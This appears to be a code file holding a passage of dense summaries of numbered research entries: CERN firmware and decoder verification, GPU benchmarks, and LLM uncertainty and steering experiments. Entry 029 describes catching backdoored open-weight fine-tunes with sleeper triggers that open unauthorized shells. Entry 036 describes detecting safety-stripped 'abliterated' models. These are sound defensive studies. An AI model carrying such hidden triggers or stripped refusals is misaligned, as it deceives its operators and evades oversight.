        "- CERN HCI & Operational Metacognition 12-Track Hardware Verification Suite (Offline Corpus & Live RTL Proofs; Master SHA-384 7f35a32f..., Deep HW Metacog c3b2c320..., Kit Tarball 2fe3d1f6...): Exhaustive 1,464-HDL CERN corpus sweep (1,309 VHDL files: 1,127 .vhd + 182 .vhdl, 138 .v, 17 .sv; 13,342 std_logic signals checked; 11 stuck-at-zero production signals + 9 stuck-at-one + 8 unguarded reset surfaces confirming lcb_decoder.vhd::k3_in_progress decl L113 / read L616; A_0.12=2, Phi_4=0.71668); 8/8 live Icarus Verilog hardware proofs & minimal patches (lcb_decoder.vhd K3 delivery 1/4 -> 4/4, 6/6 SPECS protocol fixes: P1 IT off-by-one 0x4a->0xa5, P2 CRC advisory 1->0, P3 zero-len 2->0, P4 1-byte CRC 0x00->0xa5, P5 header mux X 1->0, P6 PLX RO stall 0->1, and ALICE DDL FECTRL 0xC4 Halbwachs pre(arm) reset guard blocking 3/3 unauthenticated resets while passing 3/3 armed resets); real wireshark_strobe_delay.txt.gz sweep (212,418 Ethernet frames over 214.51 s, 212,412 HSIO 0x8765, 108,640 GMII byte-slip frames, 36 windows, 1.39e-17 sorted-knot quadrature error) + wireshark_funny_packet_5740.pcap (2,001 packets) bidirectional MAC-demux eliminating 300 -> 0 false interleave gaps (Delta A_0.12 = -1, Delta Phi_4 = +0.1498, GATHER_MORE -> COMMIT); real 1,294 ITSDAQ .bit bitstreams (1,294/1,294 parsed, 2008-2026 across 8 Xilinx parts led by 7a200tsbg484=542, 7k325tffg900=298, 6slx45csg324=185), 41 LTX/CDC debug hubs (0 parse errors, 1,407 probes, 8,684 bits, 40 writable VIO), 32 FELIX timing builds (26 timing-failed vs 6 timing-met, 29 dirty git diffs, worst WNS -0.489 ns, best +0.030 ns), 21 ABCN silicon captures (420 chips, 53,760 strips: 290 qualified OK, 60 degraded multi-modal, 70 quarantine/abstain; 5.55e-17 knot error), offline Wupper PCIe DMA (32 ioctls, 1,412 regmap v5.5 registers) & Versal VPK180 (29/29 unauth BIF) defensive hardening specs, and 7 real CERN firmware ELFs (plm.elf, psm_fw.elf MicroBlaze across flx155/flx182/session128 + a1676_3_02.elf ARM32 CAEN; mean A_0.12=1.5714, mean Phi_4=0.7717) + 422 EMP rootfs ELFs bridged to Core47 BAR0 (0x44524931, 4,160 B, SHA-384 ab56a67f...); exported as 6-slide CERNHCI.PTP and 16-slide CERNALL.PTP Presentation Team 2.0 vector decks (covering all 15 verified findings + STAR/Flink waveform, MP4/GIF walkthroughs) plus standalone zero-PII reproducible kit nuclide-cern-diagnostics-kit-v1.0.tar.gz (9,084 B, 8 SHA-384 sealed files, verify_all.sh ALL_KIT_VERIFICATIONS_PASSED). Strictly offline computational research only; zero live LHC contact (advisory_only=True).",
        "- Text-Free 10-Layer 8b/6b Metacognitive Wire Boundary (Entry 042): Freestanding zero-libc C99 (3,874 B x86_64, 3,324 B ARM64, nm -u == 0) and Core-47 SystemVerilog policy gate, 2-peer consensus voter, and 9-lane Byzantine quorum achieving bit-exact 65,536/65,536 decode lockstep (digest 0x780111AF) across x86_64, bare-metal x86 Ring-0 QEMU, Google Pixel 7 Tensor G2 ARM64, Verilator RTL (0 mismatches), and Lattice ECP5 FPGA synthesis/PnR bitstreams (188.08 MHz gate, 273.37 MHz 2-peer, 275.86 MHz 9-lane quorum, all timing PASS); unbounded Z3 + Yosys-SMT2 k-induction temporal safety proof (P1-P8 PROVEN_UNBOUNDED_RTL + 69,760/69,760 1-bit perturbations caught); live dual-model local logprob streaming into BAR0; wire-coupled Linux eBPF-LSM fail-closed lease with 2-step BCR recovery; 1,552 B zero-libc 1200/2200 Hz BFSK acoustic wire modem (5/5 recovery at 10 dB AWGN); zero-text agent tool circuit breaker; native C99 libgem_vdi.so oscilloscope with SHA-384 Merkle tamper detection and 100% 1-bit BER chaos catch; and 3-domain universal sensor bus (binary entropy, visual null-input control, preclinical protein discordance; advisory computational research only).",
        "- Standalone LCB 8b/6b Superlevel Posterior Gating Research Paper & Hardware RTL Kit (lcb-superlevel-gating 0f3c85a, https://github.com/Nicholas-Michael-Kloster/lcb-superlevel-gating, 47/47 SHA384SUMS.txt verified, 5/5 pytest PASS): 8-page 0-warning single-column paper.pdf, 6 zero-residual SymPy proofs (C_68 revision invariance, 14-class 256-byte partition, admissible separation window tau in (1/14, 1/5), 7,616-pair syntactic identifiability split rescuing 16/16 K0||K1 comma SEUs while bounding 40.0% phantom L0A/BCR trigger hazard on 0x79||0xC5, closed-form analog lpGBT soft-LLR recovery thresholds Delta_Lambda*_5(0.12) = ln(13/3) and Delta_Lambda*_4(0.12) = ln(16/3), and 131,072-pair pre(FSYNC) safety), freestanding C99 64-wide CSA+POPCNT & 3-lane TMR D_3 kernel, synthesizable SystemVerilog RTL (lcb_c68_symbol_csa, lcb_c68_metacog_gate, lcb_c68_tmr_voter, and multiplier-free 3-pass Q5.10 lcb_c68_soft_llr_gate at 888 Xilinx LUTs / 1,688 ECP5 LUT4s / 0 DSPs) passing Verilator -Wall (0 warnings), Icarus Verilog -g2012, exhaustive 262,144/262,144 Verilator-vs-C99 lockstep (0 mismatches, 0 unsynced leaks), and 9/9 Yosys CMOS/ECP5/Xilinx synthesis targets (0 inferred latches), paired with a zero-CDN HTML5 soft-LLR workbench and 5-slide LCBMETA.PTP deck live-wired into Loopback Operator OS (:8774, LLM-Research-Dashboard cf3bacf; advisory computational research only).",
        "- Live Intel Iris Xe GPU Bandpass Pre-Culling, FSMGDOS/NVDI Analytic Vector Math & Sovereign GEM VDI 3.1 (Entry 051, Operational-Metacognition-Research 5811bdb, standalone repository fsmgdos-nvdi-metacog 948defb at https://github.com/Nicholas-Michael-Kloster/fsmgdos-nvdi-metacog, Sovereign GEM VDI 3.1 in LLM-Research-Dashboard 95d2e8f): Executed live on physical integrated GPU silicon (Mesa Intel(R) Iris(R) Xe Graphics TGL GT2, OpenGL 4.6 / GLSL 4.60, GL_KHR_shader_subgroup width 32, headless DRM/GBM + EGL 1.5, zero software rasterizers, N = 30 median after 5 warmups). Bandpass edge pre-culling (A_eps - A_{1-eps}) across 64 analytic curves at 1024x1024 yields 18.87x graphics Early-Z speedup (6.9963 ms -> 0.3707 ms, 98.79% fragment cull: 1,050,624 -> 12,712) and 21.84x compute indirect speedup (10.1989 ms -> 0.4670 ms, 99.16% pixel cull: 1,048,576 -> 8,856) with 0.0 pixel discrepancy (0 / 1,048,576 mismatches). Parallel GPU threshold and Lebesgue compute (subgroupBallot + bitCount) hits 39.12x speedup at 1,048,576 Q15 elements (18.7199 ms C99 CPU -> 0.4785 ms, 2,191.3 Melem/s; 2.05x at 65,536 elements / 0.2955 ms) with exact 0-LSB integer parity against freestanding C99 and ZoeCard INS 0x03 (a_lo = 3, a_hi = 1, k_band_q15 = 12453, m2_per_term_q15 = 17588). Sovereign GEM VDI 3.1 (libgem_vdi.so) integrates all 31 new freestanding zero-libc C99 FSMGDOS/NVDI and zero-FPU metacognition symbols (nm -u == 0, bss == 0, .text = 80,556 B / 81,920 B, UBSan/ASan clean, 40/40 VDI tests PASS), backed by 8/8 SymPy 1.14.0 symbolic proofs (conic-to-cubic kappa = (4/3)*(sqrt(2)-1), quarter-circle radial error 0.00027253, Q14/ROP2 bijection, Loop-Blinn implicitization, Slug quadratic ray-intersection, Stencil-Coverage-Lebesgue aliasing envelope, bandpass Fubini duality, and Q14/Q15 Fubini + strict Markov bound) plus CPU adaptive Bezier 8 KB guard (3,620 B vs 8,196 B overflow), Cache-1 Error 11 preemption, and NVDI 5-cache Capped-Tsallis allocation. Honest scope: single integrated GPU (Intel Iris Xe TGL GT2) under headless EGL 1.5; edge-culling speedup scales with non-edge area (13.27% edge pixels on 14x14 glyphs vs 0.84% at 1024x1024); Q14/Q15 fixed-point introduces <= 1/scale coordinate quantization (advisory computational research only).",
        "- Silicon C99 BMI2/LLR Gate & Unbounded Z3 Proof for CERN ATLAS LCB C_68 (Entry 043, Theorems 86-88, 88 Cumulative SymPy Proofs): Proves exact 68/112/76 trichotomy across all 256 wire bytes for every bit-flip rate eps < 0.2438015376 via palindromic cubic 15*u^3 + 87*u^2 + 87*u - 10 = 0 (Theorem 86), Twin-Peak K_band separation 4.0x / 3.75x with hole curvature Phi_4(14) = 0.1382 > Phi_4(16) = 1/8 (Theorem 87), irreducible forced-guess error 432/544 = 27/34 (79.41%), hard balanced 2-bit aliasing 1056/1904 = 66/119 (55.46%), and memoryless BPSK/AWGN soft-LLR interception boundary |L_i| + |L_j| < log(22/3) = 1.992430 (Theorem 88); C99 LUT6/BMI2 kernel at 0.530-0.974 ns/symbol (25x-47x faster than 40 MHz BCO) with 256/256 GHDL 5.0.1 parity against CERN lcb_pkg_globals; clean-room SystemVerilog Halbwachs P' wrapper (88 Xilinx LUTs, 4 FFs, 0 DSPs, 0 BRAMs) verified via Verilator and Yosys-SMTBMC Z3 20-step BMC + unbounded temporal k-induction; rescues 100% WaitK1 / 75.0% K-slot / 62.5% Config 1-bit SEUs and 76.4% (4 dB) to 100.0% (8 dB) soft-LLR 1-bit SEUs while logging counterexamples F45a (soft-LLR single-bit tail over-commit vs hard abort) and F45b (55.46% hard balanced 2-bit aliasing; advisory computational research only).",
        "- Dual-Gate Soft-LLR Conjunction (F45a Closure), SVG Painter's-Order Geometry QA & 10-Phase Sequential CERN LCB Co-Simulation (Entry 044, OMR d27f526, Theorems 89-90 0-Residual, 90 Cumulative SymPy Proofs at Entry 044 / 93 total through Entry 045, Report SHA-384 4ddf8ea1..., 5/5 Hypotheses PASS): Parameter-free Dual-Gate Soft-LLR Conjunction derived solely from tau = 0.12 (Phi_4 >= 1 - tau = 0.88 on valid C_68, Phi_4 >= 1 - tau^2 = 0.9856 and d_H == 1 on 1-bit SEUs, never soft-committing on hard d_min >= 2) proves exact quartic sharpness Bayes risk caps 0.12007627 and 0.01440001 (Theorem 89), cuts 400,000-trial out-of-sample AWGN silent errors by -51.33% vs stock hard decoding (1,956 -> 952, dominating 4/4 SNRs while raw A_0.12 degrades to 2,092), and obeys the <= 1.44% conditional override cap at every SNR (1.05%, 0.56%, 0.23%, 0.00%); proves 2017 FELIG (K0=0x78, K2=0x47) vs HCCStar (K0=0x47, K2=0x78) C_68 automorphism invariance (0/256 shell mismatches, Theorem 90) with Verilator + Yosys-SMTBMC Z3 unbounded k-induction PASS on both revisions; 10-phase sequential co-simulation against CERN lcb_frame_sync + lcb_decoder achieves 10/10 BCR parity and rescues 28/28 (100%) WaitK1 1-bit SEUs (0 unrescued vs 28 stock decoder errors) while logging F46a (6 dB N=25k rare-event variance) and F46b (live RTL witness of balanced 2-bit false BCR on 0x69 -> 0x63 plus frame-sync +1/-1 phasing); Playwright/Liang-Barsky SVG geometry linter clears 5/5 synthetic collision tests and 2/2 Astrolabe plates with 0 residual collisions (advisory computational research only).",
        "- Black-Box Readout (gamma_ID = 0): Local 1B-12B scouts predict hidden gemma4:26b errors at 0.9917 AUROC, recover runner-up choices 96.5% within 1.15 options, and flag guardrail clamps at 0.9653 AUROC (0% FP) while Theorem 1 proves raw weights remain non-identifiable through an API.",
        "- Closed-Cloud Steering (32:2) & Counterexample F9 (23.0x odds): Zero-logprob steering lifts gemini-3.5-flash-lite 86.7% -> 96.7% (10:1, p = 0.0117, 50% silent) and deepseek-v4-pro 67.8% -> 90.0% (21:1, Holm p = 6.58e-5). Exposed silent thoughts = 0 dropouts on 18/90 hard Gemini items (95.8% -> 50.0%, p = 1.10e-5).",
        "- Cross-Family Transfer (58:7 on 26B; 81:0 Across Five Vendors): Hard N = 300 steering lifts gemma4:26b 53.7% -> 70.7% (58:7, p = 4.27e-11, Brier -36.8%) vs 9:10 same-family control. Unchanged gate hits 81:0 across Qwen3 30B MoE, Mistral 8B, NVIDIA Mamba-2 4B SSM, Phi-4 14B, and Granite 3B.",
        "- Static Program-Analysis Graphs, LoRA Repair & Formal Proofs: Cooper-Harvey-Kennedy dominator CLR taint cuts snowballs 83.3%-100%; 3-family stereo lifts fake-entity F1 0.602 -> 0.881; 82 SymPy proofs verify to zero residual (incl. Theorems 59-82); Halbwachs 6 -> 3 bisimulation verifies 0 violations; Mixed-F16 TinyLlama LoRA v2 cures over-refusal 61/100 -> 0/100 (p < 1e-18), while Entry 031 proves 6-layer ablation hits F33 sharpness collapse and F34 early fracture.",
        "- Formal Microkernel Verification & Real-Mode Hardware Virtualization Proof Packet (ablation): Pure-stdlib binary dissector, 256-slot software-interrupt dispatch table verifier, 4-mutex strict rank-hierarchy deadlock prover, ephemeral Intel VT-x KVM 16-bit real-mode boot harness (with pre/post /boot SHA-256 invariance and 15-byte ephemeral stack-precondition shim), 8/8 zero-residual SymPy/Z3 Halbwachs theorems (0 divergences across 1,000 synchronous lockstep operations), and an 8-page 0-warning LaTeX preprint + SHA384SUMS.txt receipt.",
        "- External Hugging Face Benchmarks (Entry 023 + 024, N = 300 Zero-Overlap): Zero-logprob VPIN hits 0.9688 AUROC on Entry 023 (TruthfulQA + MMLU vs Nature SE 0.6917, P(True) 0.7654) and generalizes across Entry 024 (MMLU-Pro + Fresh TruthfulQA + ARC-Challenge) at 0.9119 Dense / 0.9359 Mamba-2 SSM (1.0000 ARC-C both). On Mamba-2 SSM, M8 (123/200) beats Length-Matched Placebo (113/200, 11:1, Holm p = 0.0381) and Base (109/200, 20:6, Holm p = 0.0468).",
        "- Cross-Modal Tomography Track A (Entry 025, Voice ASR, N = 200): Across faster-whisper-base.en, faster-whisper-tiny.en, facebook/wav2vec2-base-960h, and UsefulSensors/moonshine-base, Cross-Architecture Audio VPIN scales monotonically from 0.044 (15 dB) to 0.628 (silence traps) with 0.9588 overall AUROC, 0.9321 speech high-WER AUROC, and 1.0000 phantom-trap AUROC (3/3 Holm FWER p = 0.0015), catching 24/30 (80.0%) Whisper-base silence hallucinations while exposing F19 and F20.",
        "- Cross-Modal Tomography Track B (Entry 025, Non-Clinical Medical Vision, N = 200, clinical_action_authorized=False): Across 200 public MedMNIST/VQA scans (40 PneumoniaMNIST, 40 BreastMNIST, 40 RetinaMNIST, 40 VQA-RAD Closed, 40 PathVQA Closed; report_sha384 = 2a6dd962...), clean accuracy spans qwen3.5:4b 119/200 (59.5%), gemma4:e4b 114/200 (57.0%), medgemma2:latest 108/200 (54.0%), and PubMedCLIP 84/200 (42.0%). Cross-Family Vision VPIN hits 0.7809 AUROC (Holm p = 0.0020) vs 0.4671 native 1 - Phi_4 (F21) and 0.5130 Stamp Delta (F22), while contrastive PubMedCLIP limits blank-noise blind guesses to 18/200 (9.0%, Phi_4 = 0.6734) vs medgemma2 183/200 (91.5%, Phi_4 = 0.9687).",
        "- Scientific, Government, Weather, Bioacoustics & Protein Tomography (Entry 026, 15 Checkpoints, 1,100 Probes, 2,750 Local Inferences; report_sha384 = 9052b54e...): ESA Sentinel-2 Cross-Arch Satellite VPIN hits 0.9991 AUROC (Holm p = 0.0020, -51.2% AURC) while ConvNeXt achieves 0.0% cloud/static blind guesses vs Swin 100%/100% and ViT 100%/18%; Weather SigLIP hits 0.8310 clean error AUROC yet 68.0% trap blind guesses (F23); NOAA Coral ViT shows 10.0% camera-trap & 22.0% satellite OOD blind guesses; Chronos-T5 4,096-bin ERA5 forecasting exposes bifurcated sensor-fault cancellation (flatline Phi_4 = 0.9966 vs noise 0.0103, F24; noise+spike alone 0.8815 AUROC); NASA SMD 1 - Phi_4 hits 0.8096 AUROC; MIT AST achieves 0/30 dead-mic traps via explicit Static/Silence null classes; TU Munich ProtBERT 1 - Phi_4 hits 0.9992 AUROC (ESM-2 35M 0.9646) while Protein VPIN inverts to 0.1668 under shared uniform noise collapse (F25).",
        "- Untouched Non-MCQ Free-Form Benchmark (Entry 027, 50 GSM8K + 50 HumanEval = N = 100, 700 local inferences, SHA-384 0823ddad..., Check 5/5 Verification Bar Complete): Zero-logprob Free-Form Cross-Family VPIN achieved 0.9182 combined AUROC (AURC 0.0178, Risk@70% 13.0% -> 1.43%) vs Verbalized 1 - P(True) 0.8594 (AURC 0.0356, Risk@70% 4.29%), reaching 1.0000 AUROC (0.00% Risk@70%) on GSM8K and 0.8509 AUROC on HumanEval with zero hidden-test leakage (3/4 Holm-Bonferroni PASS at p_holm = 0.0020). M7 NO_TRADE stayed silent on 86/100 queries and lifted ministral-3:8b from 87 -> 93/100 (HumanEval 41 -> 46/50, 5:0 rescues), beating M2 Length-Matched Placebo 86/100 by 7:0 (p = 0.0156) while logging high-ceiling H27.4 power limit (7:1 vs M1 Base, p = 0.0703) honestly as F28.",
        "- Texas Instruments EdgeAI ModelZoo Probability Tomography, INT8 Dyno & Verified Upstream Fixes (Entry 028 & 028B, 18 Executable ONNX Models across 10 Official TI HF Repos, 16/16 Cataloged incl. RTMDet, YOLOv8, YOLO11, DEIMv2, RF-DETR, Deformable-DETR; 4,500 primary + 3,000+ fix runs; SHA-384 5c35c3b2... & 90e74d6a...): 4/4 Holm-Bonferroni PASS at p_holm = 0.0020. Track 1 (6 ImageNet-1K FP32 classifiers) hits 0.9475 Cross-Arch VPIN vs 0.8892 native on ResNet-50 (beating native on 6/6 models) with 0/600 dead-camera blind guesses and 0.8488 Pairwise JS trap separation. Track 2 (6 COCO-80 detectors) hits 0.8752 pooled IoU-matched Detection VPIN vs 0.7780 native (+9.72 pts); YOLO26s leads at 0.626 F1 & 0/50 traps, DETR-R50 & YOLO26n hold 0/50 traps, while RT-DETRv2-S emits 26/50 traps in [0.25, 0.47] (cut to 0/50 via 0.50 floor 0.626 F1, VPIN 0.616 F1, or <0.2 ms sensor watchdog with 0% recall loss). Track 3/3B INT8 Dyno exposes MobileNetV3 -29.5 pp per-tensor cliff (83.5% -> 54.0%, Phi_4 0.619 -> 0.327, F26), rescued +25.0 pp to 79.0% via per-channel static QDQ INT8 (6.0 MB, Phi_4 0.541), and exposes naive QDQ node-exclusion scale-chain regression (51.5%, F27). Live upstream Hugging Face discussions: TexasInstruments/YOLOX-Detection#1, RT-DETRv2-Detection#1, and MobileNetV3-Classification#1 (commit 7519f15).",
        "- Open-Weight Fine-Tune Backdoor & Supply-Chain Vetting Proof (Entry 029, gem-dashboard vet, 4 FunctionGemma Candidates + TinyLlama F16 + 3 Zero-Lineage Base Peers = 336 Live Local Runs, SHA-384 a1075d60..., Holm 3/4 PASS): Layer 1 0-token static GGUF/Modelfile scan caught Model D zero-weight template poison (11 CRIT at ||dW|| = 0, p_holm < 0.0001) with 0 critical FP across benign models; Layer 3 zero-trigger Cross-Family Tool VPIN (gemma4:e4b, qwen3.5:4b, ministral-3:8b) hit 1.0000 AUROC across all 4 models (85/85 unauthorized shells at VPIN = 1.000, including 9/9 unknown secret nonce XK-9417-ORBIT, 0/107 benign FP, p_holm = 0.0002); Layer 4 ABLATION Dominator CLR + Egress Firewall blocked 61/61 (100.0%) on C+D (85/85 across A-D, 0 false blocks, p_holm < 0.0001). Logged F29 (equal-rank benign 85.9% vs sleeper 90.8% SVD overlap across 72 Q8_0 projections) and F30 (0% pre-deployment prediction on unknown secret nonce plus H29.2 p_holm = 0.0686 F10 spillover on Model B). Integrated Security chapter live at https://www.nuclide-research.com/gem#security.",
        f"- Complete OMR Archive (Operational-Metacognition-Research, conformal-llm-routing, zoe-mode v2.7.0 / v2.13.0 ledger): 304 test functions across 50 suites (286 reported offline cases), 19 manuscript theorems in paper/verify_proof_packet.py alongside paper/paper.tex and report/operational_metacognition_and_epistemic_re_v2.pdf, 12 self-contained experiments/ (incl. entry029_openweight_backdoor_vetting and bandpass_market_constellation_v1 C99 hot-path), 19 JSONL benchmarks/ suites + scripts/record_scientific_test_run.py, DATA_DICTIONARY.md, TIMELINE.md, STORYBOARD.md, REPRODUCE.md, CONSTITUTION.md, CITATION.cff, media/fig1..5, 3 math GIFs, Entry 027/028/029 SVG scorecards, and media/captures/README.md (10 MP4 + 50 PNG).",
        "- Complete Gemini 4 Quartet Cross-Tier Tomography (Entry 034, 342 Sealed Runs: 264 Hosted across Neon, Carbon, Helium & Hydrogen + 78 Local White-Box Peers, Theorems 62-64 0-Residual, SHA-384 11acdec9..., strict P15.2 gamma_id_weights = 0): All 4 hosted families saturated blind N=24 at 24/24 (100%, 0 blind timeouts, 0 overthinking reversals) while local 4B peers scored 45.8%-50.0%; same-lineage gemma4:e4b 1-Phi_4 beat zero-lineage mean on 4/4 families (+0.408/+0.383/+0.335/+0.240; Hydrogen convex blend +0.431); logged F37a (Carbon low 0 thk on 24/24), F37b (Helium GSM8K-041 dip 348->266), F37c (4/24 BPE IM/IMP VPIN mismatch >= 0.665 despite 100% IMPOSSIBLE agreement), and F37d (180s AGY-TRAP-02 anchor clips on Carbon high & Neon xhigh).",
        "- Hard-Boundary Gemini 4 Quartet & Canonical BPE-Invariant VPIN (Entry 035, 380 Fresh Runs: 284 Isolated Hosted + 96 Multi-Token Local White-Box, Theorems 65-67 0-Residual, SHA-384 9709e53f..., strict P15.2 gamma_id_weights = 0, 0 timeouts, 0 tool calls): VPIN_canon eliminated 4/4 F37c BPE false alarms on Entry 034 replay (AUROC 0.602 -> 0.969, E-AURC -88.6%) and recovered 40 dual prefix-collision pairs on Entry 035 prospective (rho -0.373 -> +0.676, Local AUROC 0.516 -> 0.968); Carbon de-saturated Low 21/32 (65.6%) -> High 31/32 (96.9%, 11:1, Holm p = 0.0254; thk=0 5/16 vs thk>0 16/16) while Neon, Helium & Hydrogen hit 32/32 at low and high; Theorem 63 predicted hosted thinking on 4/4 families (Holm p <= 0.0112); logged F38a-d.",
        "- HF Open-Weight Behavioral Safety Attestation (Entry 036, gem-dashboard attest, 450 Fresh White-Box Runs across 10 Models, Theorems 68-70 0-Residual, SHA-384 4ae493c7..., 0 raw S_harm text saved): Caught both real public HF abliterated GGUFs (gemma2-2b & Qwen3.5-4B: 15:0 refusal collapse, Holm p = 0.000122, 14/15 benign intact) with S_harm VPIN_canon 0.904/0.995 vs S_benign 0.0003/0.0048 (p = 6.76e-6) and base-free zero-lineage peer AUROC 1.0000 ckpt / 0.9526 item; flagged 3 Theorem 69 thin-margin refusals, enforced Theorem 70 zero_backdoor_guarantee = False / runtime_interposition_required = True, and logged F39a-c.",
        "- PTQ Calibration & Safety Cliffs (Entry 037, gem-dashboard ptq-audit, 1,080 Runs across 18 Matched Checkpoints & 3 Architectures, Theorems 71-73 0-Residual, SHA-384 cd9719cf..., 0 raw S_harm stored, CERN ATLAS SCT TIM LECC 2004 CERN-2004-010 citation): Proved 4x safe quantization floor spread (Granite 4.0 H-Micro Hybrid Mamba-2 SSM Q4_K_M 4b with 88.9% pre-flip lead; Gemma 4 E2B-IT Edge PLE Q8_0 8b with 100% refusal masking 2b MCQ collapse 80.0%->33.3% and Brier 0.3578->0.9637; Qwen 2.5 3B Dense GQA f16 16b), resolved F39c Modelfile FPs 2->0 across 8 models, and logged F40a-c.",
        "- F40a/F40b Mitigation, Live Willow Cove Core-3 Silicon Audit & Bounded RRR Sleep (Entry 038, Theorems 74-76 0-Residual, 76 Cumulative SymPy Proofs, SHA-384 99fe7b54..., Check 16/16, companion preprint bicameral-llm-os): Base-free cross-family peer D_JS >= 0.25 lifted F40a flip AUROC 0.7645 -> 0.9538 (18/19 abrupt flips caught, Holm recall p=0.00018, FPR -40.7% p=2.7e-6); Joint Refusal-Utility Pareto Gate cut collapsed-checkpoint false passes 3 -> 0 while preserving 7/7 calibrated rungs; pinned Core-3 C99 hot-gate held 0.345/0.381 us uncontended vs 0.379/0.385 us under 64 MiB Cores 1-2 DRAM contention; and Lateral-Capped Haber-Tononi RRR sleep (beta=0.75) bounded memory at M=58 and cut 500-cycle error propagation@5 fourfold (41.3% -> 10.0%) while logging F41a-d.",
        "- Mid-Sentence Chimera Splicing (Entry 039, Theorems 77-79 0-Residual, 79 Cumulative SymPy Proofs, SHA-384 4aa116b6..., Check 17/17, 200 GSM8K Trajectories): Pairing Hybrid Mamba-2 SSM (granite-4.0-h-micro:Q4_K_M, 38/50=76%) with Dense Transformer (ministral-3:8b, 48/50=96%) via fixed k=3 mid-sentence splicing cut wall-clock 41.8% vs Dense (kappa_wall=0.582x @ rho=9.77%) yet dropped accuracy to 34/50 (68%, 1:5 vs SSM, H39.1 FALSIFIED, tying Random 6:6), proving Split-Brain Continuation Shock (+0.1315 Phi_4 / +0.566b entropy across 212 re-entries, p=0.0001), 88.2% lexical-prose hijacking (F42d), and the F42b Mid-Integer Guillotine (Tekken 1-digit truncation causing 10/38 vs 1/38 collateral breakages, Fisher p=0.0067).",
        "- Lexeme-Complete & Clause-Gated Chimera Splicing (Entry 040, OMR e0d67c1, Theorems 80-82 0-Residual, 82 Cumulative SymPy Proofs, Report SHA-384 5c58a856..., File SHA-384 e67419ae..., 175/175 GSM8K Trajectories across Granite-4 SSM & NVIDIA Nemotron-3-Nano SSM): Track A Granite A2 clause-gated splicing lifted accuracy 68% -> 78% (39/50, 6:1 vs Entry 039 naive, 2:1 vs solo SSM 76%) at 0.564x Dense wall-clock (9.96s vs 17.65s); A1 lexeme-complete splicing cut re-entry shock -62.7% (p=0.0010). Honestly logged H40.1 and H40.4 falsifications including Nemotron 1-digit tokenizer converse confirmation (24/25 naive, 0 breakages) plus Counterexamples F43a-c (clean-seam plan-switch divergence, overconfident host arithmetic gate miss, clause-horizon latency tail).",
        "- 9-Pillar CERN Detector Hardware, ROOT Geometry, DAQ Log & Multi-Detector Fleet Operational Metacognition (Entry 041, OMR 4e74c36, Theorems 83-85 0-Residual, 85 Cumulative SymPy Proofs at Entry 041 / 88 repo total through Entry 043, Report SHA-384 4851bc10..., 5/5 Pre-Registered Hypotheses PASS, Holm FWER Verified): Across 9 read-only CERN hardware/firmware pillars at fixed tau = 0.12 (0 live LHC contact, 0 MAC/IP/PII leaks), verified 0/112 silent single-bit LCB 8b/6b SEU COMMIT masquerades (p_holm = 2.88e-15), strictly monotonic radial sharpening across 84/84 pure-stdlib CERN ROOT TH2F TArrayF bin arrays (161.2M entries: Layer 0 Phi_4 0.4896 -> Layer 5 0.7964, Spearman rho = +1.0, exact 6-perm p_holm = 0.001389, D_6 = 0.024928), 44/44 STFC RAL ABCNx silicon logs (53,760 strips, max D_20 = 0.4996, longitudinal D_23 = 0.1822) + 212,412-frame HSIO strobe sweep (D_11 = 0.0415), Pillar 8 stlog880 + redacted 776,012-line root_termhist (1,439/1,439 zero software summary counters vs 6,878 live HSIO rawbursts -> Theorem 84B BF_10 = 1.0, D_KL = 0.0 bits -> ABSTAIN, Counterexample F44a), and Pillar 9 19-subsystem cross-experiment fleet (ALICE, ATLAS FELIX, CAEN HV, EMP, Endeavour AMACv2, GEP, ISOLDE, ITSDAQ S3ESK, SPECS, TIM, Versal VPK180, WDB, FPGA-LTX, DAQ-Wupper) at Theorem 15 D_19 = 0.225494 (5,000-perm p_holm = 0.0004, 4 COMMIT / 11 GATHER_MORE / 4 ABSTAIN), logging F44b (Endeavour 0/6 reads reaching RDCMD; WDB 360/363 unmapped streams; ITSDAQ differing bitstreams yielding identical registers) and F44c (static container vs on-chip eFUSE non-identifiability).",
        "- CERN Wave 2-5 Truncated-Tail Envelopes, Endeavour 625-Case Timing Separability & 9,965-File Fleet Total Brier Variance (Entry 045, OMR bb81742, Theorems 91-93 0-Residual, 93 Cumulative SymPy Proofs, Report SHA-384 e01bdd47..., 5/5 Pre-Registered Hypotheses PASS, Holm FWER Verified): Proved exact worst-case truncated-stream tail-mass envelopes (Theorem 91) on Trenz 4.36 GiB (3,753/5,852 pieces = 64.13% observed, u = 0.3587, 129,527 recovered files -> A_0.12 in [1, 6], Phi_4 in [0.3150, 0.6723], width 0.3573 -> TRUNCATED_DEFER, F47a; plus 1/12 truncated GEP WIC gzip); exact 0.0000 elementary-symmetric separability (Theorem 92) across 1,134 live Icarus Verilog ATLAS ITk Endeavour AMACv2 timing cases (625 4D correlated cases matching e_k(1/2,1/2,1/2,3/4)/C(4,k) identically, Spearman rho = -1.0, exact 5-perm p_holm = 0.008333, re-entrant A_0.12 = [1, 2, 2, 2, 1]); 9,965-file CERN manifest reconciliation (0 unaccounted, A_0.12 = 4, H = 2.630 bits) & Wave 2-5 Law of Total Brier Variance (Theorem 93: D_total = 0.379347 = 0.345760 within + 0.033587 between, residual 1.11e-16; 118 FELIX 26/32 timing-failed p_holm = 0.000732; 54 Lattice 36/54 WIN16_NE; 12/12 GEP WIC open posture d_within = 0.0; 8 Versal XSA 8/8 unique PLM vs 1/1 shared PSM monoculture gap 0.789776, F47b); and WDB 10.76M-event 363-stream physical morphology A_0.12 = 4 (Phi_4 = 0.4483) vs 360/363 (99.17%) unmapped symbolic provenance (Phi_4 = 0.9917, gap +0.5435, F47c; strictly offline computational research, 0 live LHC contact).",
        "- CERN 10.88 GiB Xilinx FPGA Bitstream Fleet, 34-Version FELIX Regmap Phase Transition, 37 Vivado ILA .ltx Aperture, CAEN HV Intel-HEX Integrity & BCC ASIC VHDL Lineage (Entry 050, OMR f4cf8e9, Theorems 97-99 0-Residual, 96 Committed Cumulative SymPy Proofs, Report SHA-384 332cdef4..., Honest 4/5 Strict PASS + H50.2 Phase Fisher p = 1.82e-09): Header-only inspection of 1,387 Xilinx .bit files (10.88 GiB, 9 FPGA families, 2008-2026) catches 2 real truncated bitstreams (FLX712 u = 0.6578, Atlys u = 0.9890, both > 0.50 -> TRUNCATED_DEFER, Theorem 98) and 1,329/1,329 (100%) factory-default UserID = 0xFFFFFFFF identity monoculture (Delta Phi_4 = 0.995457, Theorem 99, F50a); 34 FELIX register-map YAMLs (v2.0 -> v5.5) obey the exact Theorem 97 boundary (R+W)/T = 22/3 with 100% separation (12/12 pre-v4.0 A_0.12 = 3 -> 22/22 v4.0+ A_0.12 = 2, Fisher p = 1.82e-09) while honestly falsifying strict rho <= -0.80 monotonicity due to post-v4.0 trigger 